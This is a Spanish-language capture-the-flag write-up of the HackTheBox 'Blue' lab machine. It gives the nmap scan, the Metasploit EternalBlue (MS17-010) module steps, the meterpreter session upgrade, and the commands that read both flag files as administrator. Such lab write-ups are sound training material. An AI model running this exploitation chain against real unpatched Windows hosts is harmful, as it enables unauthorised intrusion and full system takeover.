+++ 
draft = false
date = 2026-01-10T03:29:08Z
title = "Blue Machine - HackTheBox"
kind = "machine"
os = "Windows"
difficulty = "Easy"
description = "Writeup de Blue (HTB, Easy): Windows 7 vulnerable a EternalBlue (MS17-010), explotado con Metasploit a través de SMB para obtener ambas flags."
slug = ""
authors = []
tags = ["Eternalblue", "metasploit"]
categories = []
externalLink = ""
series = []
+++

# Enumeración Nmap

**Comando:**

```bash
nmap -p- --open -sS -vvv --min-rate 5000 -n -Pn 10.10.10.40 -oG allPorts
```
En el escaneo nos dice el SO:`Windows 7 professional 7601

<img alt="Captura de Blue Machine: Enumeración Nmap" width="1081" height="657" decoding="async" src="/images/Pasted image 20251104120942.png" style="width:100%; height:auto; display:block; margin:auto;">

Si buscamos por vulnerabilidades para la versión de SO, nos aparece MS17-010, y post relacionados con eternalblue

<img alt="Captura de Blue Machine: Enumeración Nmap" width="1064" height="646" loading="lazy" decoding="async" src="/images/Pasted image 20251104121005.png" style="width:100%; height:auto; display:block; margin:auto;">

# Explotamos SMB

Por tanto utilizaremos metasploit para buscar algún modulo de eternalblue

Hacemos un

```bash
msfconsole
search eternal
```
y nos aparecen las siguientes opciones, usaremos la opción 2

<img alt="Captura de Blue Machine: Explotamos SMB" width="1821" height="727" loading="lazy" decoding="async" src="/images/Pasted image 20251104121151.png" style="width:100%; height:auto; display:block; margin:auto;">

```bash
use 2
show options
```

En las opciones debemos poner el `RHOSTS` y `LPORT`

<img alt="Captura de Blue Machine: Explotamos SMB" width="714" height="114" loading="lazy" decoding="async" src="/images/Pasted image 20251104121257.png" style="width:100%; height:auto; display:block; margin:auto;">

Y luego le damos a `run` y conseguimos una session de meterpreter

<img alt="Captura de Blue Machine: Explotamos SMB" width="1905" height="689" loading="lazy" decoding="async" src="/images/Pasted image 20251104121632.png" style="width:100%; height:auto; display:block; margin:auto;">

# Tratamos la consola

Usamos los siguientes comandos

```bash
background
search shell_to_meterpreter
use 0
```

<img alt="Captura de Blue Machine: Tratamos la consola" width="1139" height="299" loading="lazy" decoding="async" src="/images/Pasted image 20251104121917.png" style="width:100%; height:auto; display:block; margin:auto;">

Usamos la session 1 y le damos a run

```bash
set SESSION 1
run
```

Utilizamos `sessions -l` para ver las sessiones y utilizamos `session -i 2` para escogerla

<img alt="Captura de Blue Machine: Tratamos la consola" width="1221" height="293" loading="lazy" decoding="async" src="/images/Pasted image 20251104122609.png" style="width:100%; height:auto; display:block; margin:auto;">

Usamos una shell y vemos que tenemos priv de admin

<img alt="Captura de Blue Machine: Tratamos la consola" width="660" height="199" loading="lazy" decoding="async" src="/images/Pasted image 20251104122633.png" style="width:100%; height:auto; display:block; margin:auto;">

# Flag de user

Para obtener la flag de `user.txt` la buscamos con el siguiente comando

```bash
cd \
dir "user.txt" /s /b
type C:\Users\haris\Desktop\user.txt
```

# Flag de root

Para obtener la flag de altos privilegios `root.txt` utilizamos

```bash
cd \
dir "root.txt" /s /b
type C:\Users\Administrator\Desktop\root.txt
```

<img alt="Captura de Blue Machine: Flag de root" width="494" height="269" loading="lazy" decoding="async" src="/images/Pasted image 20251104122934.png" style="width:100%; height:auto; display:block; margin:auto;">
